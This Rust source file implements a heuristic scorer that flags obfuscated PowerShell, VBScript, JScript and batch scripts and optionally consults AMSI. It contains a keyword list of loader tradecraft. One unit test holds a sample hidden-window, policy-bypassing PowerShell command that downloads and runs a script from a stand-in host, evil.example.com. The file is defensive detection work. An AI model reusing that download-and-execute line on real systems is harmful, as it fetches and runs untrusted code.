//! NLP-style detector for obfuscated scripts (PowerShell / VBScript / JScript
//! / batch): scores classic obfuscation and loader tradecraft — encoded
//! commands, download-and-execute, char-code reconstruction, hidden windows,
//! execution-policy bypass, hex/unicode escapes, COM script-host abuse.
//! On Windows, script content is additionally asked to AMSI providers.
//! Score >= 7 reads as infected-grade, 4..6 as suspicious.

use std::path::Path;

pub struct Verdict {
    pub score: u32,
    pub reasons: Vec<String>,
}

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sct", "bat", "cmd", "py",
    "pl", "rb", "sh",
];

fn looks_like_script(text: &str) -> bool {
    let t = text.trim_start();
    t.starts_with("#!")
        || t.starts_with("<?xml")
        || t.to_lowercase().starts_with("<script")
        || t.starts_with("param(")
        || t.starts_with("[CmdletBinding")
}

pub fn analyze(data: &[u8], name: &Path) -> Option<Verdict> {
    let ext = name
        .extension()
        .map(|e| e.to_string_lossy().to_lowercase())
        .unwrap_or_default();
    let sample = &data[..data.len().min(512 * 1024)];
    let text = String::from_utf8_lossy(sample);
    if !SCRIPT_EXTS.contains(&ext.as_str()) && !looks_like_script(&text) {
        return None;
    }
    analyze_str(&text, &name.to_string_lossy(), crate::config::pref("amsi_scan"))
}

pub fn analyze_str(text: &str, content_name: &str, use_amsi: bool) -> Option<Verdict> {
    let low = text.to_lowercase();
    let mut score: u32 = 0;
    let mut reasons: Vec<String> = Vec::new();
    let has = |p: &str| low.contains(p);

    if has("-encodedcommand") || has("-enc ") || has("frombase64string") || has("convert.frombase64") {
        score += 3;
        reasons.push("encoded/base64 command payload".into());
    }
    if has("downloadstring")
        || has("downloadfile")
        || has("webclient")
        || has("invoke-expression")
        || has("iex(")
        || has("iex ")
        || has("invoke-webrequest")
    {
        score += 4;
        reasons.push("remote payload download + execute".into());
    }
    let mut char_seq = 0u32;
    if has("fromcharcode") {
        char_seq += 2;
    }
    if has("[char[]]") || has("[char]") {
        char_seq += 1;
    }
    if char_seq > 0 {
        score += char_seq.min(3);
        reasons.push("char-code string reconstruction".into());
    }
    if has("windowstyle") && has("hidden") {
        score += 2;
        reasons.push("hidden window".into());
    }
    if has("executionpolicy") && has("bypass") {
        score += 2;
        reasons.push("execution policy bypass".into());
    }
    let mut com = 0u32;
    if has("wscript.shell") {
        com += 2;
    }
    if has("activexobject") {
        com += 2;
    }
    if has("createobject") {
        com += 1;
    }
    if com > 0 {
        score += com.min(3);
        reasons.push("COM/script-host object abuse".into());
    }
    if has("eval(") {
        score += 2;
        reasons.push("eval() dynamic execution".into());
    }
    if longest_b64_run(text) >= 100 {
        score += 2;
        reasons.push("long base64 blob".into());
    }
    if low.matches("\\x").count() >= 10 {
        score += 2;
        reasons.push("hex escape sequences".into());
    }
    if low.matches("%u").count() >= 4 {
        score += 2;
        reasons.push("unicode %u encoding".into());
    }
    if low.matches("chr(").count() >= 8 {
        score += 2;
        reasons.push("Chr() concatenation (VBScript obfuscation)".into());
    }
    if text.lines().any(|l| l.len() > 1000) {
        score += 1;
        reasons.push("very long line(s)".into());
    }

    if use_amsi {
        if let Some(true) = crate::amsi::scan_text(text, content_name) {
            score = 100;
            reasons.push("AMSI: Windows AMSI вернул DETECTED".into());
        }
    }

    if score == 0 {
        None
    } else {
        Some(Verdict { score, reasons })
    }
}

fn longest_b64_run(text: &str) -> usize {
    let mut best = 0usize;
    let mut cur = 0usize;
    for c in text.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' {
            cur += 1;
            if cur > best {
                best = cur;
            }
        } else {
            cur = 0;
        }
    }
    best
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    #[test]
    fn benign_admin_script_is_quiet() {
        let ps = b"param([string]$Path)\nGet-ChildItem $Path | Select-Object Name, Length\n";
        let v = analyze(ps, &PathBuf::from("backup.ps1"));
        assert!(v.is_none() || v.unwrap().score < 4);
    }

    #[test]
    fn encoded_loader_scores_high() {
        let blob = "A".repeat(160);
        let ps = format!(
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand {}; IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/a.ps1')",
            blob
        );
        let v = analyze(ps.as_bytes(), &PathBuf::from("update.ps1")).expect("flagged");
        assert!(v.score >= 7, "score={} reasons={:?}", v.score, v.reasons);
    }

    #[test]
    fn js_charcode_obfuscation_flagged() {
        let js = "var s='';var c=[104,116,116,112];for(i=0;i<c.length;i++){s+=String.fromCharCode(c[i]);}eval(s);";
        let v = analyze(js.as_bytes(), &PathBuf::from("x.js")).expect("flagged");
        assert!(v.score >= 4, "score={} reasons={:?}", v.score, v.reasons);
    }

    #[test]
    fn binary_is_not_script() {
        let v = analyze(b"MZ\x90\x00binary\x00\x01", &PathBuf::from("app.exe"));
        assert!(v.is_none());
    }
}
